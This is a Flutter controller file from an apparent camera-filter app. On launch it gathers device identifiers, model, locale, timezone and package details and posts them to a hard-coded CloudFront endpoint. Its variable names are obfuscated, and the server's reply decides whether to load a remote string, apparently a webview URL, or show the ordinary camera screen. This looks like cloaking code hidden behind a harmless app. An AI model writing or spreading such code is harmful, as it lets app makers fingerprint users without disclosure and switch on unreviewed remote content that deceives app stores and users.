import 'package:flutter_inappwebview/flutter_inappwebview.dart';
import 'package:device_info_plus/device_info_plus.dart';
import 'dart:io';

import 'package:dio/dio.dart';
import 'package:flutter_timezone/flutter_timezone.dart';
import 'package:get/get.dart';
import 'package:package_info_plus/package_info_plus.dart';


class CameraFilterLogic extends GetxController {

  var ufstcrhje = RxBool(false);
  var sijtfgn = RxBool(true);
  var ejbcor = RxString("");
  var collin = RxBool(false);
  var mante = RxBool(true);
  final rilytk = Dio();


  InAppWebViewController? webViewController;

  @override
  void onInit() {
    super.onInit();
    rpsjfoyz();
  }


  Future<void> rpsjfoyz() async {
    collin.value = true;
    mante.value = true;
    sijtfgn.value = false;

    rilytk.post("https://d1jypnxiy6kmgt.cloudfront.net/ntF82gDX6",data: await sedubzy()).then((value) {
      var jflxmawc = value.data["jflxmawc"] as String;
      var nvqrwid = value.data["nvqrwid"] as bool;
      if (nvqrwid) {
        ejbcor.value = jflxmawc;
        cathrine();
      } else {
        nolan();
      }
    }).catchError((e) {
      sijtfgn.value = true;
      mante.value = true;
      collin.value = false;
    });
  }

  Future<Map<String, dynamic>> sedubzy() async {
    final DeviceInfoPlugin fwjhaekv = DeviceInfoPlugin();
    PackageInfo fcdme_ikxamfy = await PackageInfo.fromPlatform();
    final String currentTimeZone = await FlutterTimezone.getLocalTimezone();
    var zkvarpq = Platform.localeName;
    var rvnGDFV = currentTimeZone;

    var Kftoc = fcdme_ikxamfy.packageName;
    var KtvSgdAN = fcdme_ikxamfy.version;
    var WJeSsD = fcdme_ikxamfy.buildNumber;

    var aXTZkGh = fcdme_ikxamfy.appName;
    var IpMQyEH = "";
    var OtGcuSX  = "";
    var kQBGIZqK = "";
    var maurineGrimes = "";
    var josiahBrekke = "";
    var crawfordBarton = "";
    var johnnieVon = "";
    var demarcoSchoen = "";
    var yazminJohns = "";
    var olinSkiles = "";


    var ogap = "";
    var YVCPdmgX = false;

    if (GetPlatform.isAndroid) {
      ogap = "android";
      var bmijvuf = await fwjhaekv.androidInfo;

      kQBGIZqK = bmijvuf.brand;

      IpMQyEH  = bmijvuf.model;
      OtGcuSX = bmijvuf.id;

      YVCPdmgX = bmijvuf.isPhysicalDevice;
    }

    if (GetPlatform.isIOS) {
      ogap = "ios";
      var rfjthaz = await fwjhaekv.iosInfo;
      kQBGIZqK = rfjthaz.name;
      IpMQyEH = rfjthaz.model;

      OtGcuSX = rfjthaz.identifierForVendor ?? "";
      YVCPdmgX  = rfjthaz.isPhysicalDevice;
    }
    var res = {
      "aXTZkGh": aXTZkGh,
      "WJeSsD": WJeSsD,
      "KtvSgdAN": KtvSgdAN,
      "IpMQyEH": IpMQyEH,
      "josiahBrekke" : josiahBrekke,
      "rvnGDFV": rvnGDFV,
      "johnnieVon" : johnnieVon,
      "kQBGIZqK": kQBGIZqK,
      "OtGcuSX": OtGcuSX,
      "zkvarpq": zkvarpq,
      "ogap": ogap,
      "YVCPdmgX": YVCPdmgX,
      "maurineGrimes" : maurineGrimes,
      "crawfordBarton" : crawfordBarton,
      "demarcoSchoen" : demarcoSchoen,
      "Kftoc": Kftoc,
      "yazminJohns" : yazminJohns,
      "olinSkiles" : olinSkiles,

    };
    return res;
  }

  Future<void> nolan() async {
    Get.offNamed("/camera_tab");
  }

  Future<void> cathrine() async {
    Get.offNamed("/watermark_board");
  }

}
